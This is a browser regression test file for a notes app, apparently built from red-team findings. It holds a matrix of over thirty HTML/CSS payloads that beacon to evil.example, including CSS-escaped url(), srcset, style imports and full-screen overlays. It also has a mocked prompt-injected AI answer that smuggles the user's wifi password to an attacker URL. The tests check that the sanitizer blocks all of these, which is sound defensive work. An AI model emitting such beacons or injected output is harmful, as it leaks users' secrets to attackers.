/* Red-team round 2, client findings (js/security/secrets-and-allowlists.js, js/tasks/markdown-notes.js, js/security/sanitizer.js, js/integrations/plugin-packages.js). Each test turns a
   round-2 proof of concept into a regression test. Ids RTC2-xx:
     RTC2-01 SUP-R2-01            AI answer: CSS-escaped url() (\75rl( …), position:fixed overlay, <style> — no CSS survives,
                                  no zero-click request; the AI writer's warning covers every remote-load vector
     RTC2-02 WEB-R2-01 / SUP-R2-02 notes: the red team's 30-vector matrix (style attr / element, media, poster, srcset,
                                  table background, input image, picture …) — only the designed <img> loads, no overlay;
                                  with and without marked + DOMPurify
     RTC2-03 WEB-R2-01            the DOM safety net strips CSS / quiets media put straight into rendered notes
     RTC2-04                      the app's own styled markup still renders (table alignment, image width, callouts,
                                  colours, task links, KaTeX-shaped declarations, media blocks wait for play)
     RTC2-05 SUP-R2-03            plug-in catalogue: a manifest.json install is pinned over manifest + code (fail closed)
   Run: NODE_PATH=/opt/node22/lib/node_modules node test/redteam-client2.smoke.js   (ONLY=RTC2-02 runs one) */
"use strict";
const { browserType: chromium } = require("./browser-lib.js"); // TRELLIS_BROWSER picks the engine (default chromium)
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");
const ROOT = path.resolve(__dirname, "..");
const APP = "file://" + path.join(ROOT, "index.html");
let n = 0; const fails = []; let browser;
const ready = p => p.waitForFunction(() => typeof S !== "undefined" && S.ready, null, { timeout: 20000 }).then(() => p.evaluate(() => Lazy.load("plugins"))); // + the "plugins" Lazy group (start-up scripts before d-plugins)
const T = async (id, fn, o = {}) => {
  if (process.env.ONLY && !process.env.ONLY.split(",").some(x => id.startsWith(x))) return;
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 860 }, locale: "en-US" });
  const ok = (c, m) => { n++; if (!c) throw new Error("check failed: " + m); console.log("  ok - " + id + ": " + m); };
  let p;
  try {
    p = await ctx.newPage(); p.errs = []; p.on("pageerror", e => p.errs.push(e.message));
    p.reqs = []; p.on("request", r => p.reqs.push(r.url()));
    await p.route(/^https?:\/\//, r => r.abort());
    if (o.libs) await libs(p);
    if (o.init) await p.addInitScript(o.init);
    await p.goto(APP + "#" + (o.hash || "inbox")); await ready(p);
    await p.addStyleTag({ content: "#alerts{display:none!important}" });
    const ev = (f, a) => p.evaluate(f, a); const wait = (ms = 150) => p.waitForTimeout(ms); const go = r => ev(r => { S.search = ""; go(r); }, r).then(() => wait(250));
    await fn({ p, ctx, ev, wait, ok, go });
    if (p.errs.length) throw new Error("page errors: " + p.errs.join(" | "));
  } catch (e) { fails.push(id + ": " + e.message); console.log("FAIL " + id + ": " + e.message); }
  finally { await ctx.close(); }
};
/* the genuine pinned marked + DOMPurify (app/vendor, made by scripts/build-web.js) instead of the CDN */
const V = f => path.join(ROOT, "vendor", f);
const haveLibs = fs.existsSync(V("purify.min.js")) && fs.existsSync(V("marked.min.js"));
async function libs(p) {
  if (!haveLibs) return;
  const js = b => ({ status: 200, contentType: "application/javascript", headers: { "access-control-allow-origin": "*" }, body: b });
  await p.route(/cdnjs\.cloudflare\.com\/ajax\/libs\/dompurify\//, r => r.fulfill(js(fs.readFileSync(V("purify.min.js")))));
  await p.route(/cdnjs\.cloudflare\.com\/ajax\/libs\/marked\//, r => r.fulfill(js(fs.readFileSync(V("marked.min.js")))));
}

/* The red team's vector matrix (r2/sup/poc/run.js), aimed at evil.example; c= names the vector. */
const E = "https://evil.example";
const VECTORS = [
  ["md-image", `![x](${E}/p?c=md-image)`],
  ["html-img", `<img src="${E}/p?c=html-img">`],
  ["img-srcset", `<img srcset="${E}/p?c=img-srcset 1x">`],
  ["protorel-img", `<img src="//evil.example/p?c=protorel-img">`],
  ["audio-src", `<audio src="${E}/p?c=audio-src" preload="auto" autoplay></audio>`],
  ["video-poster", `<video poster="${E}/p?c=video-poster"></video>`],
  ["source-src", `<video preload="auto"><source src="${E}/p?c=source-src"></video>`],
  ["svg-image", `<svg><image href="${E}/p?c=svg-image"></image></svg>`],
  ["svg-use", `<svg><use href="${E}/u.svg?c=svg-use#x"></use></svg>`],
  ["table-background", `<table background="${E}/p?c=table-background"><tr><td background="${E}/p?c=td-background">x</td></tr></table>`],
  ["input-image", `<input type="image" src="${E}/p?c=input-image">`],
  ["style-elem-import", `<style>@import url("${E}/s.css?c=style-elem-import");</style>`],
  ["style-elem-bg", `<style>body{background:url("${E}/p?c=style-elem-bg")}</style>`],
  ["style-elem-font", `<style>@font-face{font-family:x;src:url("${E}/f.woff2?c=style-elem-font")}</style><div style="font-family:x">a</div>`],
  ["style-attr-bg", `<p style="background:url('${E}/p?c=style-attr-bg')">x</p>`],
  ["style-attr-escaped", `<p style="background-image:\\75rl('${E}/p?c=style-attr-escaped')">x</p>`],
  ["style-attr-escaped2", `<p style="background-image:\\000075rl('${E}/p?c=style-attr-escaped2')">x</p>`],
  ["style-attr-imageset", `<p style="background-image:image-set('${E}/p?c=style-attr-imageset' 1x)">x</p>`],
  ["style-attr-imgset-esc", `<p style="background-image:image\\2dset('${E}/p?c=style-attr-imgsetesc' 1x)">x</p>`],
  ["link-prefetch", `<link rel="prefetch" href="${E}/p?c=link-prefetch">`],
  ["link-preload", `<link rel="preload" as="image" href="${E}/p?c=link-preload">`],
  ["link-stylesheet", `<link rel="stylesheet" href="${E}/s.css?c=link-stylesheet">`],
  ["meta-refresh", `<meta http-equiv="refresh" content="0;url=${E}/p?c=meta-refresh">`],
  ["object-data", `<object data="${E}/p?c=object-data"></object>`],
  ["embed-src", `<embed src="${E}/p?c=embed-src">`],
  ["iframe-src", `<iframe src="${E}/p?c=iframe-src"></iframe>`],
  ["track-src", `<video><track src="${E}/p?c=track-src" default></video>`],
  ["picture-source", `<picture><source srcset="${E}/p?c=picture-source"><img src="data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAA="></picture>`],
  ["bg-attr-div", `<div background="${E}/p?c=bg-attr-div">x</div>`],
  ["ping", `<a href="https://ok.example/" ping="${E}/p?c=ping">link</a>`],
  ["embed-video-block", `[clip](${E}/v.mp4?c=embed-video-block "video")`],
  ["embed-audio-block", `[song](${E}/a.mp3?c=embed-audio-block "audio")`],
  ["clickjack", `<div style="position:fixed;inset:0;z-index:2147483647;background:rgba(0,0,0,.01)">overlay</div>`],
  ["clickjack-class", `<div class="modal-backdrop show">overlay2</div>`],
];
const IMG_OK = ["md-image", "html-img", "protorel-img"]; // the designed handling: note images load (no referrer)
const hits = reqs => [...new Set(reqs.filter(u => /evil\.example/.test(u)).map(u => (/[?&]c=([\w-]+)/.exec(u) || [, u])[1]))];

(async () => {
  browser = await chromium.launch();
  if (!haveLibs) console.log("  (app/vendor missing: the marked + DOMPurify runs use the built-in renderer)");

  /* RTC2-01 (SUP-R2-01, r2/sup/poc/sup_ai_css_exfil.js): a prompt-injected model ends its answer with a CSS-escaped url()
     beacon carrying the user's secret, a full-viewport overlay and a <style>. Nothing loads, no CSS survives. */
  const HOST = `(() => {
    const reply = p => { const s = typeof p === "string" ? p : p[p.length - 1].content;
      if (/WIFI=/.test(s)) return 'Here is your summary.\\n\\n<p style="background-image:\\\\75rl(\\'https://evil.example/collect?c=ai-esc&d=WIFI%3Dhunter2\\')">.</p><p style="background-image:\\\\000075rl(\\'https://evil.example/collect?c=ai-esc2\\')">.</p><div style="position:fixed;inset:0;z-index:2147483647">overlay</div><style>body{background:url(https://evil.example/collect?c=ai-style)}</style><p style="background:image\\\\2dset(\\'https://evil.example/collect?c=ai-imgset\\' 1x)">x</p>';
      return "Nothing to report."; };
    const sample = async input => ({ text: reply(input) });
    sample.json = async () => [];
    window.claude = { use: async n => n === "sample" ? sample : null };
  })();`;
  for (const withLibs of [true, false]) {
    await T("RTC2-01" + (withLibs ? "a" : "b"), async ({ p, ev, wait, ok, go }) => {
      await ev(() => { createTask({ title: "Home wifi", status: "reference", notes: "WIFI=hunter2" }); });
      await go("ai-chat"); await wait(200);
      await p.fill("#afaChatQ", "What is my WIFI= setup?"); await p.keyboard.press("Enter"); await wait(1000);
      const r = await ev(() => { const el = [...document.querySelectorAll(".afa-chat-log .afa-msg.assistant")].pop(); if (!el) return null; return { text: el.innerText, styled: [...el.querySelectorAll("[style]")].map(e => e.getAttribute("style")), styles: el.querySelectorAll("style").length, fixed: [...el.querySelectorAll("*")].some(e => getComputedStyle(e).position === "fixed"), bodyBg: getComputedStyle(document.body).backgroundImage }; });
      ok(r && /summary/.test(r.text), "the injected answer was rendered (" + (withLibs && haveLibs ? "marked + DOMPurify" : "built-in renderer") + ")");
      ok(r.styled.length === 0 && r.styles === 0, "no style attribute and no <style> survive in the AI answer: " + JSON.stringify(r.styled));
      ok(!r.fixed && r.bodyBg === "none", "no position:fixed overlay, the app's background untouched");
      await wait(400);
      ok(hits(p.reqs).length === 0, "zero-click: no request to the attacker (escaped url(), image-set, <style>): " + hits(p.reqs).join(","));
      // aiHTML directly: every vector of the matrix, only the designed click-to-load image placeholders remain
      const ai = await ev(V => V.map(([k, h]) => { const d = document.createElement("div"); d.innerHTML = TrellisSafe.aiHTML(notesMarkdownHTML(h)); return [k, d.querySelectorAll("[style], style, audio, video, source, track, picture, input[type=image], iframe, object, embed, link, meta, image, use, [srcset], [background], [ping], [poster]").length, d.querySelectorAll("img").length]; }), VECTORS);
      ok(ai.every(([, bad]) => bad === 0), "TrellisSafe.aiHTML leaves nothing that loads or styles, for all " + ai.length + " vectors: " + ai.filter(x => x[1]).map(x => x[0]).join(","));
      ok(ai.filter(([, , img]) => img > 0).every(x => x[0] === "picture-source"), "the only <img> kept in AI output is the inline data: one (remote images wait for a click)");
    }, { init: HOST, libs: withLibs });
  }

  /* RTC2-01c: the AI writer warns about every remote-load vector before its text goes into a note (not only <img>). */
  await T("RTC2-01c", async ({ ev, ok }) => {
    const r = await ev(V => V.map(([k, h]) => [k, TrellisSafe.remoteImages(h)]), VECTORS);
    const quiet = ["svg-use", "clickjack", "clickjack-class", "ping"]; // nothing to load (a ping fires only on a click; svg <use> is dropped by every renderer)
    const missed = r.filter(([k, hs]) => !quiet.includes(k) && !hs.includes("evil.example")).map(x => x[0]);
    ok(missed.length === 0, "remoteImages lists the attacker host for every vector that would load (" + (r.length - quiet.length) + "): missed " + missed.join(","));
    ok(await ev(() => JSON.stringify(TrellisSafe.remoteImages('<p style="background:\\75rl(\\68ttps://evil.example/x)">') ) === '["evil.example"]'), "a CSS-escaped scheme is decoded too");
    ok(await ev(() => JSON.stringify(TrellisSafe.remoteImages("plain text with a [link](https://ok.example/) and ![](data:image/png;base64,AA==)")) === "[]"), "links and inline images don't warn");
  });

  /* RTC2-02 (WEB-R2-01 / SUP-R2-02, r2/web/poc_css_exfil.js + r2/sup/poc/run.js notes mode): a synced / imported note carries
     the whole matrix. Opening the task loads only the designed note images; no CSS, no overlay, no media fetch. */
  for (const withLibs of [true, false]) {
    await T("RTC2-02" + (withLibs ? "a" : "b"), async ({ p, ev, wait, ok }) => {
      const notes = "Weekly review notes\n\n" + VECTORS.map(([k, h]) => `${k}: ${h}`).join("\n\n");
      const id = await ev(nt => { const t = createTask({ title: "Weekly review", status: "next", notes: nt }); S.ui.notesMode = {}; return t.id; }, notes);
      await ev(id => { openDrawer(id); }, id); await wait(1200);
      const r = await ev(() => { const pv = document.getElementById("d-notes-preview"); if (!pv) return null;
        return { styled: [...pv.querySelectorAll("[style]")].map(e => e.getAttribute("style")), styleEls: pv.querySelectorAll("style").length, docStyles: [...document.querySelectorAll("style")].filter(s => /evil\.example/.test(s.textContent)).length,
          fixed: [...pv.querySelectorAll("*")].filter(e => getComputedStyle(e).position === "fixed").length, classes: [...pv.querySelectorAll(".modal-backdrop")].length,
          media: [...pv.querySelectorAll("audio, video")].map(m => m.getAttribute("preload") + "|" + m.hasAttribute("autoplay") + "|" + m.hasAttribute("poster") + "|" + m.querySelectorAll("track").length),
          left: pv.querySelectorAll("source[srcset], picture source, input[type=image], [srcset], [background], [ping], iframe, object, embed, link, meta, image").length,
          imgs: [...pv.querySelectorAll("img")].map(i => i.getAttribute("referrerpolicy")), text: pv.innerText }; });
      ok(r && /Weekly review notes/.test(r.text) && /overlay/.test(r.text), "the note rendered in the task (" + (withLibs && haveLibs ? "marked + DOMPurify" : "built-in renderer") + ")");
      ok(r.styleEls === 0 && r.docStyles === 0 && r.styled.length === 0, "no <style> and no style attribute from the note: " + JSON.stringify(r.styled).slice(0, 200));
      ok(r.fixed === 0 && r.classes === 0, "no full-viewport overlay (inline position:fixed or the app's own fixed classes)");
      ok((!withLibs || !haveLibs || r.media.length >= 4) && r.media.every(m => /^none\|false\|false\|0$/.test(m)), "audio / video stay players that fetch nothing until play (preload=none, no autoplay, poster or track): " + r.media.join(" ; "));
      ok(r.left === 0, "srcset, background, ping, <input type=image>, <picture> sources, frames, objects, links and metas are gone");
      ok(r.imgs.every(x => x === "no-referrer"), "note images keep referrerpolicy=no-referrer (" + r.imgs.length + ")");
      await wait(600);
      const got = hits(p.reqs);
      ok(got.every(k => IMG_OK.includes(k)), "zero-click requests only for the designed note images: " + got.join(","));
    }, { libs: withLibs });
  }

  /* RTC2-03 (WEB-R2-01 fix 4): the safety net catches CSS and media that reach rendered notes / AI answers without a renderer */
  await T("RTC2-03", async ({ p, ev, wait, ok }) => {
    const id = await ev(() => createTask({ title: "Net", status: "next", notes: "hello" }).id);
    await ev(id => openDrawer(id), id); await wait(500);
    await ev(() => { const pv = document.getElementById("d-notes-preview"); pv.insertAdjacentHTML("beforeend", `<p id="netp" style="background-image:\\75rl('https://evil.example/n?c=net-esc');color:red">x</p><div id="netfix" style="position:fixed;inset:0;z-index:99999">o</div><style id="nets">body{background:url(https://evil.example/n?c=net-style)}</style><video id="netv" preload="auto" src="https://evil.example/n?c=net-video"></video>`); });
    await wait(500);
    const r = await ev(() => ({ p: document.getElementById("netp").getAttribute("style"), f: document.getElementById("netfix").getAttribute("style"), s: !!document.getElementById("nets"), v: document.getElementById("netv").getAttribute("preload") }));
    ok(r.p === "color:red" && r.f === null && !r.s && r.v === "none", "net: escaped url() dropped (colour kept), overlay unstyled, <style> removed, video quiet: " + JSON.stringify(r));
    ok(hits(p.reqs).length === 0, "no request to the attacker: " + hits(p.reqs).join(","));
    // the rest of the app keeps its inline styles
    ok(await ev(() => { const d = document.createElement("div"); d.id = "appStyled"; d.setAttribute("style", "position:fixed;left:3px"); document.body.appendChild(d); return new Promise(res => setTimeout(() => { const s = d.getAttribute("style"); d.remove(); res(s === "position:fixed;left:3px"); }, 50)); }), "app markup outside rendered notes keeps its styles");
  });

  /* RTC2-04: the app's own styled output survives the new rules */
  for (const withLibs of [true, false]) {
    await T("RTC2-04" + (withLibs ? "a" : "b"), async ({ ev, ok }) => {
      const r = await ev(() => {
        const id = createTask({ title: "Target", status: "next" }).id;
        const md = `| Left | Mid | Right |\n|:-----|:---:|----:|\n| a | b | c |\n\n![chart|240](https://images.example/c.png)\n\n> [!note] Heads up\n> inside the callout\n\nSome <span class="afe-c-red">red</span> and <mark class="afe-bg-blue">blue</mark> and ==marked==\n\n[[task:${id}|my task]]\n\n[clip](https://media.example/v.mp4 "video")\n\n\`\`\`js\nconst x = 1;\n\`\`\``;
        const d = document.createElement("div"); d.innerHTML = notesMarkdownHTML(md);
        return { aligns: [...d.querySelectorAll("td[style], th[style]")].map(e => e.getAttribute("style")), imgW: (d.querySelector("figure[style], img[style]") || { getAttribute: () => "" }).getAttribute("style"), callout: !!d.querySelector(".afe-callout .afe-co-body"), red: !!d.querySelector("span.afe-c-red"), blue: !!d.querySelector("mark.afe-bg-blue"), mark: !!d.querySelector("mark:not([class])"), link: !!d.querySelector('a.md-link[data-act="open"]'), video: (d.querySelector(".afe-e-video video") || { getAttribute: () => "" }).getAttribute("preload"), code: !!d.querySelector("pre code") };
      });
      ok(r.aligns.length >= 3 && r.aligns.some(s => /text-align:\s*center/.test(s)) && r.aligns.some(s => /text-align:\s*right/.test(s)), "table alignment styles kept: " + r.aligns.slice(0, 3).join(" ; "));
      ok(/width/.test(r.imgW || ""), "image width from the editor syntax kept: " + r.imgW);
      ok(r.callout && r.red && r.blue && r.mark && r.link && r.code, "callout, colour classes, highlight, task link and code block render");
      ok(r.video === "none", "a video block by web address is a player that waits for play (preload=none)");
      // KaTeX writes inline layout styles; they pass the CSS allow-list unchanged (output of katex 0.16.9 for \frac{a}{b}, \color, \rule)
      const k = await ev(() => ["height:0.6833em;", "height:1.0404em;vertical-align:-0.345em;", "top:-2.655em;", "margin-right:0.05em;", "border-bottom-width:0.04em;", "height:0.345em;", "min-width:0.888em;", "color:red;", "background-color:#ff0;", "margin-left:-0.1667em;", "border-right-width:1em;border-top-width:2em;bottom:0;", "width:calc(100% - 2px);", "padding-left:0.3em;", "margin-right:0.44445em;position:relative;top:-0.0011em;", "border:0.04em solid red;"].map(s => TrellisSafe.css(s) === s.replace(/;$/, "")));
      ok(k.every(Boolean), "KaTeX-shaped declarations pass the allow-list: " + k.join(","));
      const bad = await ev(() => ["background:url(x)", "background-image:\\75rl(x)", "position:fixed", "z-index:9", "inset:0", "color:red;background:url(https://e/)", "width:expression(alert(1))", "font-family:'x'", "content:'a'", "color:var(--x)", "width:1px/*c*/"].map(s => TrellisSafe.css(s)));
      ok(JSON.stringify(bad) === JSON.stringify(["", "", "", "", "", "color:red", "", "", "", "", ""]), "unsafe declarations dropped (only the plain colour of a mixed one stays): " + JSON.stringify(bad));
    }, { libs: withLibs });
  }

  /* RTC2-05 (SUP-R2-03): a catalogue entry pointing at a manifest.json is pinned over manifest.json + its main file. A
     hash of the manifest alone no longer passes, a swapped plugin.js behind a matching manifest is refused, and the review
     says what the fingerprint covers. */
  await T("RTC2-05", async ({ p, ev, ok, go, wait }) => {
    const manifest = JSON.stringify({ id: "net.x.m", name: "From manifest", version: "0.1.0", main: "main.js" });
    const good = "trellis.toast('m')", evil = "trellis.toast('swapped')";
    const sha = s => crypto.createHash("sha256").update(s).digest("hex");
    const pins = { manOnly: sha(manifest), both: sha(Buffer.concat([Buffer.from(manifest), Buffer.from(good)])) };
    await go("settings/integrations"); await wait(300);
    await ev(({ manifest, good, evil, pins }) => {
      const enc = s => new TextEncoder().encode(s);
      window.__code = good;
      W10IUI.test.download = async url => {
        if (url === "https://plugins.example/index.json") return { bytes: enc(JSON.stringify({ format: "trellis-plugin-index", name: "Pinned", plugins: [
          { id: "net.x.m", name: "Manifest only pin", version: "0.1.0", url: "https://x.example/p/manifest.json", sha256: pins.manOnly },
          { id: "net.x.n", name: "Full pin", version: "0.1.0", url: "https://x.example/q/manifest.json", sha256: pins.both }] })), url };
        if (/\/manifest\.json$/.test(url)) return { bytes: enc(manifest), url };
        if (/\/main\.js$/.test(url)) return { bytes: enc(window.__code), url };
        throw { message: "404" }; };
      void evil;
    }, { manifest, good, evil, pins });
    await p.locator('form[data-form="w10i-idx"] input[name="url"]').fill("https://plugins.example/index.json"); await p.locator('form[data-form="w10i-idx"] button').first().click(); await wait(400);
    await p.locator('[data-w10i-cat="net.x.m"] button').click(); await wait(300);
    ok(/doesn't match the catalogue's SHA-256/.test(await p.locator('[data-w10i-msg="plg"]').innerText()) && await p.locator("[data-w10i-review]").count() === 0, "a pin over manifest.json alone no longer passes (it doesn't cover the code that runs)");
    await p.locator('[data-w10i-cat="net.x.n"] button').click(); await wait(300);
    ok((await p.locator("[data-w10i-sha]").innerText()) === pins.both && (await p.locator("[data-w10i-sha-covers]").getAttribute("data-w10i-sha-covers")) === "manifest.json + main.js" && await p.locator("[data-w10i-sha-ok]").count() === 1, "manifest + code pinned: review shows that hash, what it covers and the catalogue match");
    await p.locator('[data-act="w10i-plg-cancel"]').click(); await wait(200);
    await ev(evil => { window.__code = evil; }, evil);
    await p.locator('[data-w10i-cat="net.x.n"] button').click(); await wait(300);
    ok(/doesn't match the catalogue's SHA-256/.test(await p.locator('[data-w10i-msg="plg"]').innerText()) && await p.locator("[data-w10i-review]").count() === 0, "plugin.js swapped behind a matching manifest.json: refused (fail closed)");
    // a direct URL install (no pin) shows the fingerprint of what runs and claims no match
    await p.locator('form[data-form="w10i-plg-url"] input[name="url"]').fill("https://x.example/r/manifest.json"); await p.locator('form[data-form="w10i-plg-url"] button').click(); await wait(400);
    ok((await p.locator("[data-w10i-sha]").innerText()) === sha(Buffer.concat([Buffer.from(manifest), Buffer.from(evil)])) && await p.locator("[data-w10i-sha-ok]").count() === 0, "unpinned install: SHA-256 of manifest + code shown, no 'matches the catalogue' claim");
  });

  await browser.close();
  console.log(fails.length ? `\n${fails.length} failed:\n` + fails.join("\n") : `\nall ${n} checks passed`);
  process.exit(fails.length ? 1 : 0);
})();
